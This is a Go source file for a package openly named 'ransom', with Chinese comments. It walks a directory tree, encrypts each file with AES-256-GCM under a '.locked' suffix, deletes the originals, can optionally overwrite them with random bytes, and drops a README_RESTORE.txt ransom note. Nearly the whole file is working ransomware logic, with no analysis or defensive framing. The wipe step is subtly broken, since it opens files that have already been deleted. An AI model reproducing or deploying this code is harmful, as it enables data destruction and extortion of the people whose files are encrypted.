package ransom

import (
	"crypto/aes"
	"crypto/cipher"
	"crypto/rand"
	"crypto/sha256"
	"fmt"
	"io"
	"os"
	"path/filepath"
)

// Config 是执行参数。Root 为空时拒绝运行；Key 必须是 32 字节。
type Config struct {
	Root string
	Key  []byte
	Wipe bool
	Note string
}

// Run 遍历 Root，逐文件 AES-256-GCM 加密并追加 .locked 后缀；
// Wipe 为真时用随机字节覆盖原文件后再删除；最后在根目录写勒索说明。
func Run(cfg Config) (int, error) {
	if cfg.Root == "" {
		return 0, fmt.Errorf("root required")
	}
	if len(cfg.Key) != 32 {
		return 0, fmt.Errorf("key must be 32 bytes, got %d", len(cfg.Key))
	}
	count := 0
	err := filepath.Walk(cfg.Root, func(path string, info os.FileInfo, err error) error {
		if err != nil || info == nil || info.IsDir() {
			return nil
		}
		if filepath.Ext(path) == ".locked" {
			return nil
		}
		if err := encryptFile(path, cfg.Key); err != nil {
			return fmt.Errorf("%s: %w", path, err)
		}
		if cfg.Wipe {
			if err := wipeFile(path, info.Size()); err != nil {
				return fmt.Errorf("wipe %s: %w", path, err)
			}
		}
		count++
		return nil
	})
	if err != nil {
		return count, err
	}
	if cfg.Note != "" {
		_ = os.WriteFile(filepath.Join(cfg.Root, "README_RESTORE.txt"), []byte(cfg.Note), 0o644)
	}
	return count, nil
}

func encryptFile(path string, key []byte) error {
	plain, err := os.ReadFile(path)
	if err != nil {
		return err
	}
	block, err := aes.NewCipher(key)
	if err != nil {
		return err
	}
	gcm, err := cipher.NewGCM(block)
	if err != nil {
		return err
	}
	nonce := make([]byte, gcm.NonceSize())
	if _, err := io.ReadFull(rand.Reader, nonce); err != nil {
		return err
	}
	sealed := gcm.Seal(nonce, nonce, plain, nil)
	if err := os.WriteFile(path+".locked", sealed, 0o600); err != nil {
		return err
	}
	return os.Remove(path)
}

func wipeFile(path string, size int64) error {
	f, err := os.OpenFile(path, os.O_WRONLY, 0)
	if err != nil {
		return err
	}
	defer f.Close()
	buf := make([]byte, 4096)
	for written := int64(0); written < size; written += int64(len(buf)) {
		if _, err := io.ReadFull(rand.Reader, buf); err != nil {
			return err
		}
		if _, err := f.Write(buf); err != nil {
			return err
		}
	}
	return f.Sync()
}

// Digest 用于把 key 派生值写进说明，便于核对而不泄露 key。
func Digest(key []byte) string {
	sum := sha256.Sum256(key)
	return fmt.Sprintf("%x", sum[:8])
}
